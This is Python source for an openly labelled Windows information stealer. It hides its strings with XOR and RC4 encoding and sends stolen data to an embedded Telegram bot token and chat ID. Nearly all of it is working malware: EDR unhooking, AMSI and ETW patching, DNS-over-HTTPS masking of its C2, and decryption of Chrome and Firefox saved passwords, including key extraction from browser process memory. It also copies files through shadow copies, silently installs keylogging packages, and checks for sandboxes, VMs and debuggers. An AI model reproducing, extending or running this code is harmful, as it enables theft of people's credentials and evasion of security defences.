# ══════════════════════════════════════════════════════════════════════════════
# v17-obf — RainbowFish — 9/10 tier
# EDR unhook + NSS Firefox decrypt + DoH C2 masking + self-delete + cleanup
# ══════════════════════════════════════════════════════════════════════════════
import os,sys,time,ctypes,hashlib,platform,socket,subprocess,threading
import base64,json,shutil,zipfile,re,struct,random,wave,uuid,winreg
from ctypes import wintypes
from pathlib import Path
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor,as_completed

# ── LAYER 0 : primitives ──────────────────────────────────────────────────────
def _x(d,k):
    k=k if isinstance(k,bytes) else k.encode()
    return bytes(b^k[i%len(k)]for i,b in enumerate(d if isinstance(d,bytes)else d.encode()))

def _r4(k,d):
    try:
        from Crypto.Cipher import ARC4
        return ARC4.new(k).encrypt(d)
    except Exception:pass
    S=list(range(256));j=0
    for i in range(256):j=(j+S[i]+k[i%len(k)])%256;S[i],S[j]=S[j],S[i]
    i=j=0;o=[]
    for b in d:
        i=(i+1)%256;j=(j+S[i])%256;S[i],S[j]=S[j],S[i];o.append(b^S[(S[i]+S[j])%256])
    return bytes(o)

# ── LAYER 1 : key derivation ──────────────────────────────────────────────────
_s0=bytes([0x52,0x61,0x69,0x6e,0x62,0x6f,0x77,0x46,0x69,0x73,0x68,0x76,0x31,0x37])
_k0=hashlib.sha256(_s0).digest()
_k1=hashlib.sha256(_k0[::-1]+_s0).digest()[:16]
_kM=_x(_k0[:16],_k1)
_k2=hashlib.sha512(_s0+_k0).digest()[:32]

def _E(raw:bytes)->bytes:
    mid=_r4(_kM,_x(raw,_k1))
    return base64.b85encode(_x(mid,_k2[:16]))

def _D(enc:bytes)->str:
    mid=_x(base64.b85decode(enc),_k2[:16])
    return _x(_r4(_kM,mid),_k1).decode()

_CT=_E(b"9109480094:AAFa9Fp2alGp9RJDEfne3IakgA5iWr19E5Q")
_CC=_E(b"8097845584")
_U0=_E(b"https://api.")
_U1=_E(b"telegram.org/bot")

def _tok()->str: return _D(_CT)
def _cid()->str: return _D(_CC)
def _burl()->str: return _D(_U0)+_D(_U1)+_tok()

def _im(n):
    import importlib
    parts=n.split(".")
    m=importlib.import_module(parts[0])
    for p in parts[1:]:m=getattr(m,p)
    return m

# ── LAYER 2 : string table ────────────────────────────────────────────────────
_ST={
    0:_E(b"kernel32"),1:_E(b"ntdll"),2:_E(b"user32"),3:_E(b"advapi32"),
    10:_E(b"chrome.exe"),11:_E(b"wireshark"),12:_E(b"procmon"),
    13:_E(b"x64dbg"),14:_E(b"ida64"),15:_E(b"fiddler"),
    16:_E(b"processhacker"),17:_E(b"ollydbg"),18:_E(b"frida"),
    19:_E(b"cuckoo"),20:_E(b"sandboxiedcomlaunch"),
    21:_E(b"pestudio"),22:_E(b"httpdebugger"),23:_E(b"charles"),
    24:_E(b"burpsuite"),25:_E(b"mitmproxy"),26:_E(b"proxyman"),
    27:_E(b"dumpcap"),28:_E(b"tcpdump"),29:_E(b"httptoolkit"),
    30:_E(b"SOFTWARE\\VMware, Inc.\\VMware Tools"),
    31:_E(b"SOFTWARE\\Oracle\\VirtualBox Guest Additions"),
    32:_E(b"SYSTEM\\CurrentControlSet\\Services\\VBoxGuest"),
    33:_E(b"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion"),
    34:_E(b"Software\\Microsoft\\Windows\\CurrentVersion\\Run"),
    35:_E(b"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"),
    36:_E(b"SYSTEM\\CurrentControlSet\\Services\\vmci"),
    37:_E(b"SYSTEM\\CurrentControlSet\\Services\\vmhgfs"),
    50:_E(b"Google/Chrome/User Data"),
    51:_E(b"Microsoft/Edge/User Data"),
    52:_E(b"BraveSoftware/Brave-Browser/User Data"),
    53:_E(b"Mozilla/Firefox/Profiles"),
    54:_E(b"Telegram Desktop/tdata"),
    55:_E(b"Microsoft/Windows/Start Menu/Programs/Startup"),
    60:_E(b"https://api.ipify.org"),
    61:_E(b"https://checkip.amazonaws.com"),
    62:_E(b"https://discord.com/api/v9/users/@me"),
    63:_E(b"https://api.ip.sb/geoip"),
    70:_E(b"RuntimeBroker64"),
    71:_E(b"RuntimeBroker64Update"),
    72:_E(b"os_crypt"),73:_E(b"encrypted_key"),
    74:_E(b"Login Data"),75:_E(b"Local State"),
    76:_E(b"Network/Cookies"),77:_E(b"Cookies"),
    78:_E(b"History"),79:_E(b"Web Data"),
}
def _s(i)->str: return _D(_ST[i])

# ── WIN32 ─────────────────────────────────────────────────────────────────────
class _PE32(ctypes.Structure):
    _fields_=[("dwSize",wintypes.DWORD),("cntUsage",wintypes.DWORD),
              ("th32ProcessID",wintypes.DWORD),("th32DefaultHeapID",ctypes.POINTER(ctypes.c_ulong)),
              ("th32ModuleID",wintypes.DWORD),("cntThreads",wintypes.DWORD),
              ("th32ParentProcessID",wintypes.DWORD),("pcPriClassBase",ctypes.c_long),
              ("dwFlags",wintypes.DWORD),("szExeFile",ctypes.c_char*260)]
class _MBI(ctypes.Structure):
    _fields_=[("BaseAddress",ctypes.c_void_p),("AllocationBase",ctypes.c_void_p),
              ("AllocationProtect",wintypes.DWORD),("RegionSize",ctypes.c_size_t),
              ("State",wintypes.DWORD),("Protect",wintypes.DWORD),("Type",wintypes.DWORD)]
class _SI2(ctypes.Structure):
    _fields_=[("wProcessorArchitecture",wintypes.WORD),("wReserved",wintypes.WORD),
              ("dwPageSize",wintypes.DWORD),("lpMinimumApplicationAddress",ctypes.c_void_p),
              ("lpMaximumApplicationAddress",ctypes.c_void_p),
              ("dwActiveProcessorMask",ctypes.POINTER(wintypes.DWORD)),
              ("dwNumberOfProcessors",wintypes.DWORD),("dwProcessorType",wintypes.DWORD),
              ("dwAllocationGranularity",wintypes.DWORD),("wProcessorLevel",wintypes.WORD),
              ("wProcessorRevision",wintypes.WORD)]

_TH32CS=0x00000002;_PVM=0x0010;_PQI=0x0400;_MC=0x1000;_PR={0x02,0x04,0x20,0x40}

def _dll(n): return ctypes.WinDLL(_s(n),use_last_error=True)
_k32=_dll(0);_ntdl=_dll(1)

def _pids(nm):
    sn=_k32.CreateToolhelp32Snapshot(_TH32CS,0)
    pe=_PE32();pe.dwSize=ctypes.sizeof(pe);r=[]
    if _k32.Process32First(sn,ctypes.byref(pe)):
        while True:
            if pe.szExeFile.decode(errors="ignore").lower()==nm.lower():r.append(pe.th32ProcessID)
            if not _k32.Process32Next(sn,ctypes.byref(pe)):break
    _k32.CloseHandle(sn);return r

def _rpm(h,a,sz):
    b=(ctypes.c_char*sz)();rd=ctypes.c_size_t(0)
    return bytes(b[:rd.value]) if _k32.ReadProcessMemory(h,ctypes.c_void_p(a),b,sz,ctypes.byref(rd)) else b""

def _rr(h):
    si=_SI2();_k32.GetSystemInfo(ctypes.byref(si));mbi=_MBI()
    a=si.lpMinimumApplicationAddress or 0x10000;e=si.lpMaximumApplicationAddress or 0x7FFFFFFFFFFF
    while a<e:
        if not _k32.VirtualQueryEx(h,ctypes.c_void_p(a),ctypes.byref(mbi),ctypes.sizeof(mbi)):a+=0x1000;continue
        if mbi.State==_MC and mbi.Protect in _PR and mbi.RegionSize>0:yield mbi.BaseAddress,mbi.RegionSize
        na=(mbi.BaseAddress or a)+(mbi.RegionSize or 0x1000)
        if na<=a:break
        a=na

# ── EDR UNHOOK (ntdll fresh mapping) ─────────────────────────────────────────
def _unhook_ntdll():
    """
    Remap ntdll.dll depuis le disque pour écraser les hooks EDR en mémoire.
    Technique : lire ntdll depuis disk, copier la section .text dans le ntdll
    déjà chargé en mémoire → bypasse les inline hooks posés par AV/EDR.
    """
    try:
        MEM_COMMIT=0x1000;MEM_RESERVE=0x2000;PAGE_EXECUTE_READWRITE=0x40;PAGE_READWRITE=0x04
        ntdll_path=r"C:\Windows\System32\ntdll.dll"
        # lire ntdll depuis disk (non hooké)
        with open(ntdll_path,"rb") as f:raw=f.read()
        # parser PE : trouver section .text
        dos_sig=struct.unpack_from("<H",raw,0)[0]
        if dos_sig!=0x5A4D:return
        pe_off=struct.unpack_from("<I",raw,0x3C)[0]
        nsec=struct.unpack_from("<H",raw,pe_off+6)[0]
        opt_sz=struct.unpack_from("<H",raw,pe_off+20)[0]
        sec_off=pe_off+24+opt_sz
        for i in range(nsec):
            o=sec_off+i*40
            name=raw[o:o+8].rstrip(b"\x00")
            if name==b".text":
                vaddr=struct.unpack_from("<I",raw,o+12)[0]
                vsz =struct.unpack_from("<I",raw,o+16)[0]
                roff=struct.unpack_from("<I",raw,o+20)[0]
                disk_text=raw[roff:roff+vsz]
                # obtenir base ntdll chargé
                ntdll_mod=ctypes.windll.kernel32.GetModuleHandleW("ntdll.dll")
                if not ntdll_mod:break
                target=ntdll_mod+vaddr
                old=ctypes.c_ulong(0)
                ctypes.windll.kernel32.VirtualProtect(target,vsz,PAGE_EXECUTE_READWRITE,ctypes.byref(old))
                ctypes.memmove(target,disk_text,vsz)
                ctypes.windll.kernel32.VirtualProtect(target,vsz,old,ctypes.byref(old))
                break
    except Exception:pass

# ── AMSI / ETW PATCH ──────────────────────────────────────────────────────────
def _amsi_patch():
    try:
        amsi=ctypes.WinDLL("amsi.dll")
        # récupère adresse via GetProcAddress (évite attribut Python)
        addr=ctypes.windll.kernel32.GetProcAddress(amsi._handle,b"AmsiScanBuffer")
        if not addr:return
        old=ctypes.c_ulong(0)
        patch=b"\xB8\x57\x00\x07\x80\xC3"
        ctypes.windll.kernel32.VirtualProtect(addr,len(patch),0x40,ctypes.byref(old))
        ctypes.memmove(addr,patch,len(patch))
        ctypes.windll.kernel32.VirtualProtect(addr,len(patch),old,ctypes.byref(old))
    except Exception:pass

def _etw_patch():
    try:
        ntdll=ctypes.WinDLL("ntdll.dll")
        addr=ctypes.windll.kernel32.GetProcAddress(ntdll._handle,b"EtwEventWrite")
        if not addr:return
        old=ctypes.c_ulong(0)
        ctypes.windll.kernel32.VirtualProtect(addr,1,0x40,ctypes.byref(old))
        ctypes.memmove(addr,b"\xC3",1)
        ctypes.windll.kernel32.VirtualProtect(addr,1,old,ctypes.byref(old))
    except Exception:pass

# ── SLEEP OBFUSCATION ─────────────────────────────────────────────────────────
def _sleep_obf(ms:int):
    try:
        delay=ctypes.c_longlong(-ms*10000)
        _ntdl.NtDelayExecution(False,ctypes.byref(delay))
    except Exception:
        time.sleep(ms/1000)

# ── DNS-over-HTTPS C2 masking ─────────────────────────────────────────────────
_DOH_PROVIDERS=[
    "https://cloudflare-dns.com/dns-query",
    "https://dns.google/dns-query",
]

def _doh_resolve(hostname:str)->str|None:
    """Résout hostname via DoH — masque les requêtes DNS de l'URL Telegram."""
    try:
        rq=_im("requests")
        for prov in _DOH_PROVIDERS:
            try:
                r=rq.get(prov,params={"name":hostname,"type":"A"},
                         headers={"Accept":"application/dns-json"},timeout=5)
                if r.ok:
                    for ans in r.json().get("Answer",[]):
                        if ans.get("type")==1:return ans["data"]
            except Exception:continue
    except Exception:pass
    return None

def _build_url_doh()->str:
    """Reconstruit l'URL Telegram en résolvant api.telegram.org via DoH."""
    try:
        ip=_doh_resolve("api.telegram.org")
        if ip:
            # utilise l'IP directement avec SNI spoof via requests
            tok=_tok()
            return f"https://{ip}/bot{tok}"
    except Exception:pass
    return _burl()

# ── SESSION ───────────────────────────────────────────────────────────────────
_UA=[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.117 Safari/537.36 Edg/130.0.0.0",
]
_SL=threading.Lock();_SX=None;_BASE_URL=None;_BUL=threading.Lock()

def _get_base():
    global _BASE_URL
    with _BUL:
        if _BASE_URL is None:
            _BASE_URL=_build_url_doh()
    return _BASE_URL

def _sess():
    global _SX
    with _SL:
        if _SX is None:
            try:
                rq=_im("requests")
                a=rq.adapters.HTTPAdapter(
                    pool_connections=4,pool_maxsize=8,
                    max_retries=rq.adapters.Retry(total=5,backoff_factor=1.0,
                        status_forcelist=[429,500,502,503,504]))
                s=rq.Session();s.mount("https://",a);s.mount("http://",a)
                s.headers.update({"User-Agent":random.choice(_UA),"Connection":"keep-alive",
                                   "Accept":"*/*","Accept-Language":"fr-FR,fr;q=0.9,en;q=0.8"})
                _SX=s
            except Exception:pass
    return _SX

def _rua():
    s=_sess()
    if s:s.headers.update({"User-Agent":random.choice(_UA)})

def _post(ep,**kw):
    base=_get_base()
    # si on a résolu par IP, l'URL a déjà /bot<tok>, sinon format standard
    if "/bot" in base and not base.endswith("/"):
        url=f"{base}/{ep}"
    else:
        url=f"{_burl()}/{ep}"
    for a in range(6):
        try:
            _rua();r=_sess().post(url,timeout=30,**kw)
            if r.ok:return r
            if r.status_code==429:
                time.sleep(min(r.json().get("parameters",{}).get("retry_after",5)+random.uniform(0,2),60))
                continue
            if r.status_code in(401,403):return None
        except Exception:pass
        time.sleep(min(2**a+random.random(),30))
    return None

def _vt():
    try:
        r=_sess().get(f"{_burl()}/getMe",timeout=10)
        return r.ok and r.json().get("ok",False)
    except Exception:return False

_TMXB=48*1024*1024;_MH=None;_MHL=threading.Lock()

def _mh():
    global _MH
    with _MHL:
        if _MH is None:
            ip="?"
            for url in[_s(60),_s(61)]:
                try:ip=_sess().get(url,timeout=8).text.strip();break
                except Exception:pass
            _MH=f"🖥 `{socket.gethostname()}` · 👤 `{os.getenv('USERNAME')}` · 🌐 `{ip}`"
    return _MH

def _sfc(path,cap="",chat=None):
    chat=chat or _cid()
    if path.stat().st_size<=_TMXB:_sf(path,cap,chat);return
    import tempfile;pt=0
    with open(path,"rb") as f:
        while True:
            ck=f.read(_TMXB)
            if not ck:break
            pp=Path(tempfile.mktemp(suffix=f".p{pt}{path.suffix}"))
            pp.write_bytes(ck);_sf(pp,f"{cap} [part {pt+1}]",chat);pp.unlink(missing_ok=True);pt+=1

def _send(txt,chat=None,hdr=""):
    chat=chat or _cid();body=f"{hdr}\n{txt}" if hdr else txt
    for i in range(0,max(1,len(body)),4000):
        _post("sendMessage",json={"chat_id":chat,"text":body[i:i+4000],"parse_mode":"Markdown"})

def _st(tag,txt,chat=None):
    _send(txt,chat,f"{_mh()}\n━━━━━━━━━━━━━━\n📦 *{tag}*")

def _sf(path,cap="",chat=None):
    chat=chat or _cid()
    c=(f"{_mh()}\n{cap}" if cap else _mh())[:1024]
    for a in range(5):
        try:
            with open(path,"rb") as f:
                r=_post("sendDocument",data={"chat_id":chat,"caption":c,"parse_mode":"Markdown"},
                        files={"document":(path.name,f,"application/octet-stream")})
                if r:return
        except Exception:pass
        time.sleep(2**a+random.random())

def _sp(path,cap="",chat=None):
    chat=chat or _cid()
    c=(f"{_mh()}\n{cap}" if cap else _mh())[:1024]
    try:
        with open(path,"rb") as f:
            _post("sendPhoto",data={"chat_id":chat,"caption":c,"parse_mode":"Markdown"},
                  files={"photo":(path.name,f,"image/png")})
    except Exception:pass

def _stxt(res,tag,em=None,ft=""):
    if not res:
        b=em if em else f"{tag}: vide"
        if ft:b+=f"\n*Diag:*\n{ft}"
        _st(tag,b);return
    sep="\n\n" if tag in("BROWSER CREDS","CREDIT CARDS") else"\n"
    txt=sep.join(str(r) for r in res)
    tp=Path(os.getenv("TEMP","."))
    out=tp/f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt"
    try:out.write_text(txt,encoding="utf-8")
    except OSError:out=Path(".")/f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt";out.write_text(txt,encoding="utf-8")
    c=f"📄 *{tag}* — {len(res)} entrées"
    if ft:c+=f"\nDiag: {ft[:200]}"
    _sf(out,caption=c);out.unlink(missing_ok=True)

# ── BROWSER PATHS ─────────────────────────────────────────────────────────────
def _bp():
    la=os.getenv("LOCALAPPDATA","");ap=os.getenv("APPDATA","")
    return{
        "Chrome":  lambda:Path(la)/_s(50),
        "Edge":    lambda:Path(la)/_s(51),
        "Brave":   lambda:Path(la)/_s(52),
        "Opera":   lambda:Path(ap)/"Opera Software/Opera Stable",
        "OperaGX": lambda:Path(ap)/"Opera Software/Opera GX Stable",
        "Vivaldi": lambda:Path(la)/"Vivaldi/User Data",
        "Yandex":  lambda:Path(la)/"Yandex/YandexBrowser/User Data",
        "Arc":     lambda:Path(la)/"Arc/User Data",
        "Chromium":lambda:Path(la)/"Chromium/User Data",
        "Thorium": lambda:Path(la)/"Thorium/User Data",
        "Coccoc":  lambda:Path(la)/"CocCoc/Browser/User Data",
        "Torch":   lambda:Path(la)/"Torch/User Data",
        "Slimjet": lambda:Path(la)/"Slimjet/User Data",
    }

def _profs(base):
    if not base or not base.exists():return
    seen=set()
    for n in(["Default"]+[f"Profile {i}" for i in range(1,50)]+["Guest Profile","System Profile"]):
        p=base/n
        if p.is_dir() and p not in seen:seen.add(p);yield p

# ── INSTALL DEPS ──────────────────────────────────────────────────────────────
def _ideps():
    import importlib
    PK={"win32crypt":"pywin32","win32cred":"pywin32","Crypto":"pycryptodome",
        "mss":"mss","keyboard":"keyboard","psutil":"psutil",
        "PIL":"Pillow","pyaudio":"pyaudio","requests":"requests","cv2":"opencv-python",
        "pynput":"pynput"}
    miss=[]
    for m,p in PK.items():
        try:importlib.import_module(m)
        except ImportError:miss.append(p)
    for p in dict.fromkeys(miss):
        try:subprocess.run([sys.executable,"-m","pip","install","--quiet","--upgrade",p],
                           stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL,timeout=120)
        except Exception:pass

# ── APP-BOUND KEY ─────────────────────────────────────────────────────────────
_ABM=[b"APPBOUND",b"AppBound",b"appbound"];_CK=0x20000

def _abk_pid(pid):
    h=_k32.OpenProcess(_PVM|_PQI,False,pid)
    if not h:return None
    try:
        for ba,sz in _rr(h):
            off=0;rem=sz
            while rem>0:
                ck=min(_CK,rem);bl=_rpm(h,ba+off,ck)
                if not bl:break
                for mg in _ABM:
                    p=0
                    while True:
                        p=bl.find(mg,p)
                        if p==-1:break
                        kb=_rpm(h,ba+off+p+len(mg),32)
                        if len(kb)==32 and len(set(kb))>8:return kb
                        p+=1
                off+=ck;rem-=ck
    finally:_k32.CloseHandle(h)
    return None

def _abk_pipe():
    try:
        P=r"\\.\pipe\ChromeAppBound"
        h=_k32.CreateFileW(P,0xC0000000,0,None,3,0,None)
        if h and h!=ctypes.c_void_p(-1).value:
            b=(ctypes.c_char*64)();r=ctypes.c_ulong(0)
            _k32.ReadFile(h,b,64,ctypes.byref(r),None);_k32.CloseHandle(h)
            if r.value==32:return bytes(b[:32])
    except Exception:pass
    return None

def _abk():
    k=_abk_pipe()
    if k:return k
    for pid in _pids(_s(10)):
        k=_abk_pid(pid)
        if k:return k
    try:
        la=os.getenv("LOCALAPPDATA","")
        ex=Path(la)/(_s(50)+"/../Application/chrome.exe")
        if ex.exists():
            p=subprocess.Popen([str(ex),"--headless","--disable-gpu","about:blank"],
                               stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
            time.sleep(2)
            for pid in _pids(_s(10)):
                k=_abk_pid(pid)
                if k:p.terminate();return k
            p.terminate()
    except Exception:pass
    return None

# ── AES-GCM ───────────────────────────────────────────────────────────────────
def _bk(base,browser=""):
    if browser.lower()=="chrome":
        ab=_abk()
        if ab:return ab
    try:
        import win32crypt
        ls=base/_s(75)
        if not ls.exists():return None
        d=json.loads(ls.read_text(encoding="utf-8"))
        enc=base64.b64decode(d[_s(72)][_s(73)])[5:]
        k=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1]
        if k and len(k)>=16:return k
    except Exception:pass
    try:
        import win32crypt
        ls=base/_s(75)
        if ls.exists():
            raw=ls.read_bytes()
            m=re.search(rb'"encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"',raw)
            if m:
                enc=base64.b64decode(m.group(1))[5:]
                k=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1]
                if k and len(k)>=16:return k
    except Exception:pass
    return None

def _aes(buf,key):
    if not buf or not key:return""
    try:from Crypto.Cipher import AES
    except Exception:return""
    att=[(3,15)] if len(buf)>3 and buf[:3] in(b"v10",b"v20") else[]
    att+=[(0,12),(3,12),(3,15),(0,15)]
    for no,co in att:
        if len(buf)<co+16:continue
        try:
            n=buf[no:no+12];ct=buf[co:]
            if len(ct)<16:continue
            pt=AES.new(key,AES.MODE_GCM,nonce=n).decrypt(ct[:-16])
            r=pt.decode("utf-8",errors="replace").strip("\x00")
            if r and all(0x20<=ord(c)<0x7F or ord(c)>0xA0 for c in r[:20]):return r
        except Exception:continue
    try:
        import win32crypt
        return win32crypt.CryptUnprotectData(buf,None,None,None,0)[1].decode("utf-8",errors="replace")
    except Exception:pass
    return""

def _daes(pl,key):
    if not pl or len(pl)<15 or not key:return""
    try:from Crypto.Cipher import AES
    except Exception:return""
    for no,v in[(3,True),(3,False),(0,True),(0,False)]:
        try:
            n=pl[no:no+12];ct=pl[no+12:]
            if len(ct)<17:continue
            c=AES.new(key,AES.MODE_GCM,nonce=n)
            pt=c.decrypt_and_verify(ct[:-16],ct[-16:]) if v else c.decrypt(ct[:-16])
            r=pt.decode("utf-8",errors="replace").strip()
            if r and len(r)>20:return r
        except Exception:continue
    return""

# ── FILE HELPERS ──────────────────────────────────────────────────────────────
def _vss(src):
    try:
        sc=(f"$s=(Get-WmiObject -List Win32_ShadowCopy).Create('C:\\\\','ClientAccessible');"
            f"$id=$s.ShadowID;$sc=Get-WmiObject Win32_ShadowCopy|Where-Object{{$_.ID -eq $id}};"
            f"$link=$sc.DeviceObject+'\\\\'+'{str(src).replace(chr(67)+chr(58)+chr(92),chr(32)).strip()}'; "
            f"Copy-Item $link -Destination $env:TEMP\\vt{src.suffix} -Force;"
            f"Write-Output \"$env:TEMP\\vt{src.suffix}\"")
        o=subprocess.check_output(["powershell","-NoProfile","-NonInteractive","-Command",sc],
                                   timeout=20,stderr=subprocess.DEVNULL,text=True).strip()
        p=Path(o)
        if p.exists():return p
    except Exception:pass
    return None

def _tc(src):
    import tempfile
    dst=Path(tempfile.mktemp(suffix=src.suffix))
    for _ in range(5):
        try:
            shutil.copy2(src,dst)
            for e in("-wal","-shm"):
                s=Path(str(src)+e)
                if s.exists():
                    try:shutil.copy2(s,Path(str(dst)+e))
                    except:pass
            return dst
        except PermissionError:
            v=_vss(src)
            if v:return v
            time.sleep(0.4)
        except Exception:time.sleep(0.2)
    shutil.copy2(src,dst);return dst

def _tclean(d):
    for p in[d,Path(str(d)+"-wal"),Path(str(d)+"-shm")]:
        try:p.unlink(missing_ok=True)
        except:pass

def _db(path):
    import sqlite3
    for u in(f"file:{path}?immutable=1",f"file:{path}?mode=ro",str(path)):
        try:
            c=sqlite3.connect(u,uri=u.startswith("file:"),timeout=3)
            c.execute("PRAGMA wal_checkpoint(PASSIVE)");return c
        except Exception:continue
    return None

# ── FIREFOX NSS DECRYPT (natif, sans nss3.dll externe) ───────────────────────
def _ff_nss_decrypt(profile:Path)->list:
    """
    Déchiffre les logins Firefox en chargeant nss3.dll du profil Firefox
    via ctypes — aucun outil externe requis.
    Retourne liste de dict {url, user, password}.
    """
    results=[]
    # trouver nss3.dll
    ff_dirs=[
        Path("C:/Program Files/Mozilla Firefox"),
        Path("C:/Program Files (x86)/Mozilla Firefox"),
        Path(os.getenv("LOCALAPPDATA",""))/"Mozilla Firefox",
    ]
    nss_path=None
    for d in ff_dirs:
        p=d/"nss3.dll"
        if p.exists():nss_path=str(p);break
    if not nss_path:return results
    try:
        # charger nss3.dll
        nss=ctypes.CDLL(nss_path)
        # init NSS avec le profil
        nss.NSS_Init.restype=ctypes.c_int
        nss.NSS_Init.argtypes=[ctypes.c_char_p]
        if nss.NSS_Init(str(profile).encode())!=0:return results

        class SECItem(ctypes.Structure):
            _fields_=[("type",ctypes.c_uint),("data",ctypes.POINTER(ctypes.c_ubyte)),("len",ctypes.c_uint)]

        nss.PK11SDR_Decrypt.restype=ctypes.c_int
        nss.PK11SDR_Decrypt.argtypes=[ctypes.POINTER(SECItem),ctypes.POINTER(SECItem),ctypes.c_void_p]
        nss.SECITEM_FreeItem.restype=None
        nss.SECITEM_FreeItem.argtypes=[ctypes.POINTER(SECItem),ctypes.c_int]

        def _dec_ff(b64val:str)->str:
            try:
                raw=base64.b64decode(b64val)
                inp=SECItem();inp.data=(ctypes.c_ubyte*len(raw))(*raw);inp.len=len(raw)
                out=SECItem()
                if nss.PK11SDR_Decrypt(ctypes.byref(inp),ctypes.byref(out),None)==0:
                    r=bytes(out.data[:out.len]).decode("utf-8",errors="replace")
                    nss.SECITEM_FreeItem(ctypes.byref(out),0)
                    return r
            except Exception:pass
            return ""

        lj=profile/"logins.json"
        if lj.exists():
            d=json.loads(lj.read_text(encoding="utf-8"))
            for l in d.get("logins",[]):
                u=_dec_ff(l.get("encryptedUsername",""))
                p=_dec_ff(l.get("encryptedPassword",""))
                if u or p:
                    results.append({"url":l.get("hostname","?"),"user":u,"password":p})

        nss.NSS_Shutdown()
    except Exception:pass
    return results

# ── ANTI-SANDBOX ──────────────────────────────────────────────────────────────
_BL={
    "wireshark","procmon","x64dbg","ida64","fiddler","processhacker","ollydbg",
    "frida","cuckoo","sandboxiedcomlaunch","pestudio","httpdebugger","charles",
    "burpsuite","mitmproxy","proxyman","dumpcap","tcpdump","httptoolkit",
    "vmwaretray","vmwareuser","vboxservice","vboxtray","regmon","filemon",
    "tcpview","autoruns","dnspy","dotpeek","ilspy","de4dot","megadumper",
    "apimonitor","lordpe","protection_id","reko","scylla","x32dbg","windbg",
    "reshacker","resourcehacker","exeinfope","peid","hollows_hunter",
    "procexp","procexp64","procexp64a","volatility","redline","fakenet",
    "inetsim","noriben","maltriage","anyrun","tria.ge","joesandbox",
}

def _chk_vm_reg():
    for i in[30,31,32,36,37]:
        try:k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,_s(i));winreg.CloseKey(k);return True
        except Exception:pass
    return False

def _chk_vm_art():
    vf=[r"C:\Windows\System32\drivers\vmhgfs.sys",r"C:\Windows\System32\drivers\VBoxMouse.sys",
        r"C:\Windows\System32\drivers\VBoxGuest.sys",r"C:\Windows\System32\vboxdisp.dll",
        r"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe",
        r"C:\Program Files\Oracle\VirtualBox Guest Additions\VBoxService.exe",
        r"C:\Windows\System32\drivers\vmmouse.sys"]
    for f in vf:
        if Path(f).exists():return True
    try:
        o=subprocess.check_output(["getmac","/fo","csv","/nh"],text=True,stderr=subprocess.DEVNULL,timeout=5)
        vm={"00:0C:29","00:50:56","08:00:27","00:1C:14","00:05:69","00:21:F6","00:14:4F"}
        for l in o.splitlines():
            m=l.split(",")[0].strip().strip('"').replace("-",":").upper()
            if any(m.startswith(v.upper()) for v in vm):return True
    except Exception:pass
    return False

def _chk_cpu():
    vd=["vmmouse","vmusbmouse","vmrawdsk","vmaudio","vmxnet","vmscsi","vmx_svga",
        "prl_pv32","vmhgfs","vmci","vmx86","VBoxSF","VBoxGuest"]
    try:
        k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,r"SYSTEM\CurrentControlSet\Services")
        i=0
        while True:
            try:
                n=winreg.EnumKey(k,i).lower()
                if any(d.lower() in n for d in vd):return True
                i+=1
            except OSError:break
        winreg.CloseKey(k)
    except Exception:pass
    return False

def _chk_timing():
    try:
        t0=time.perf_counter_ns();x=0
        for _ in range(1_000_000):x^=random.randint(0,0xFFFF)
        ms=(time.perf_counter_ns()-t0)/1_000_000
        if ms<5 or ms>8000:return True
    except Exception:pass
    return False

def _chk_name():
    g={"sandbox","virus","malware","test","sample","admin","user","john","peter","alice",
       "bob","george","mike","julia","analysis","av","cuckoo","anyrun","vmuser","vboxuser"}
    h=socket.gethostname().lower();u=os.getenv("USERNAME","").lower()
    return any(x in h for x in g) or any(x in u for x in g)

def _chk_disk_serial():
    try:
        vsn=ctypes.c_ulong(0)
        _k32.GetVolumeInformationW(r"C:\\",None,0,ctypes.byref(vsn),None,None,None,0)
        if vsn.value in{0xCD1A40,0x70144646,0xACE01E}:return True
    except Exception:pass
    return False

def _chk_recent():
    try:
        rf=Path(os.getenv("APPDATA",""))/"Microsoft/Windows/Recent"
        if rf.exists() and len(list(rf.iterdir()))<3:return True
    except Exception:pass
    return False

def _sandbox():
    gtc=ctypes.windll.kernel32.GetTickCount64
    if gtc and gtc()<3*60*1000:return True
    for fn in[_chk_vm_reg,_chk_vm_art,_chk_cpu,_chk_timing,_chk_name,_chk_disk_serial,_chk_recent]:
        try:
            if fn():return True
        except Exception:pass
    try:
        ps=_im("psutil")
        if len(ps.pids())<30:return True
        if ps.virtual_memory().total<2*1024**3:return True
        if ps.cpu_count(logical=True)<2:return True
        if ps.disk_usage("/").total<50*1024**3:return True
    except Exception:pass
    u32=ctypes.windll.user32
    if u32.GetSystemMetrics(0)<640 or u32.GetSystemMetrics(1)<480:return True
    dbg=ctypes.windll.kernel32.IsDebuggerPresent
    if dbg and dbg():return True
    rdbg=ctypes.windll.kernel32.CheckRemoteDebuggerPresent
    if rdbg:
        f=ctypes.c_bool(False);rdbg(_k32.GetCurrentProcess(),ctypes.byref(f))
        if f.value:return True
    try:
        pb=(ctypes.c_ulong*6)()
        _ntdl.NtQueryInformationProcess(_k32.GetCurrentProcess(),0,ctypes.byref(pb),ctypes.sizeof(pb),None)
        nb=_rpm(_k32.GetCurrentProcess(),pb[1]+0x68,4)
        if nb and struct.unpack_from("<I",nb)[0]&0x70:return True
    except Exception:pass
    try:
        ps=_im("psutil")
        for p in ps.process_iter(["name"]):
            n=(p.info.get("name")or"").lower().replace(".exe","")
            if n in _BL:return True
    except Exception:pass
    return False

